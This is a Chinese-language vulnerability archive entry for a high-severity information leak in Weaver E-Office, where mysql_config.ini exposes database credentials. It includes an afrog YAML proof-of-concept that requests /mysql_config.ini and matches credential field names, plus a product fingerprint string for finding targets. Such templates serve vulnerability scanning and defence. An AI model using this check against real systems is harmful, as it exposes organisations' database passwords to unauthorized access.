---
title: 'ecology-e-office-mysql-config-leak: 泛微OA E-Office mysql_config.ini 数据库信息泄漏'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA E-Office
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/ecology-e-office-mysql-config-leak.yaml
biupoc_url: https://poc.biu.life/ti/k8MMznpO3dtB1UzaB0Gg-4yrvDR787XVlNFtT0neCJ5nL54ZNMy-4OXqAzSSSw-DaHB9iFvFlKrJK3PQDTwM1-r6TUA-FsRWd0FDh30MCUBRMgFg-nYKg8Zf0qRvhlv2x1V5RtBhJ7OuHcCtHQ
references:
- https://www.cnblogs.com/pursue-security/p/17673633.html
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AEOA%20E-Office%20mysql_config.ini%20%E6%95%B0%E6%8D%AE%E5%BA%93%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20mysql_config.ini%20%E6%95%B0%E6%8D%AE%E5%BA%93%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html
- https://www.hackjie.com/docs/3333.html
- https://rivers.chaitin.cn/blog/cqli76h0lnec5jjug6hg
- https://vulners.com/seebug/SSV:90168
- https://blog.51cto.com/u_12364708/11337568
- https://docs.escape.tech/documentation/reference/vulnerabilities/ecology_mysql_config/
- https://cn-sec.com/archives/3005370.html
---

# ecology-e-office-mysql-config-leak: 泛微OA E-Office mysql_config.ini 数据库信息泄漏

> 数据来源：[BiuPoC](https://poc.biu.life/ti/k8MMznpO3dtB1UzaB0Gg-4yrvDR787XVlNFtT0neCJ5nL54ZNMy-4OXqAzSSSw-DaHB9iFvFlKrJK3PQDTwM1-r6TUA-FsRWd0FDh30MCUBRMgFg-nYKg8Zf0qRvhlv2x1V5RtBhJ7OuHcCtHQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA E-Office
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微 E-Office mysql_config.ini文件可直接访问，泄漏数据库账号密码等信息app="泛微-EOffice"

## PoC

```yaml
id: ecology-e-office-mysql-config-leak

info:
  name: 泛微OA E-Office mysql_config.ini 数据库信息泄漏
  author: zan8in
  severity: high
  verified: true
  description: |-
    泛微 E-Office mysql_config.ini文件可直接访问，泄漏数据库账号密码等信息
    app="泛微-EOffice"
  tags: ecology,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: GET
      path: /mysql_config.ini
    expression: response.status == 200 && response.body.bcontains(b'dataurl') && response.body.bcontains(b'datauser') && response.body.bcontains(b'datapassword')
expression: r0()
```

独立文件：[`pocs/2025/2025_ecology-e-office-mysql-config-leak-泛微oa-e-office-mysql-config-ini-数据库信息泄漏.yaml`](../../pocs/2025/2025_ecology-e-office-mysql-config-leak-泛微oa-e-office-mysql-config-ini-数据库信息泄漏.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/ecology-e-office-mysql-config-leak.yaml
- https://www.cnblogs.com/pursue-security/p/17673633.html
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AEOA%20E-Office%20mysql_config.ini%20%E6%95%B0%E6%8D%AE%E5%BA%93%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20mysql_config.ini%20%E6%95%B0%E6%8D%AE%E5%BA%93%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html
- https://www.hackjie.com/docs/3333.html
- https://rivers.chaitin.cn/blog/cqli76h0lnec5jjug6hg
- https://vulners.com/seebug/SSV:90168
- https://blog.51cto.com/u_12364708/11337568
- https://docs.escape.tech/documentation/reference/vulnerabilities/ecology_mysql_config/
- https://cn-sec.com/archives/3005370.html
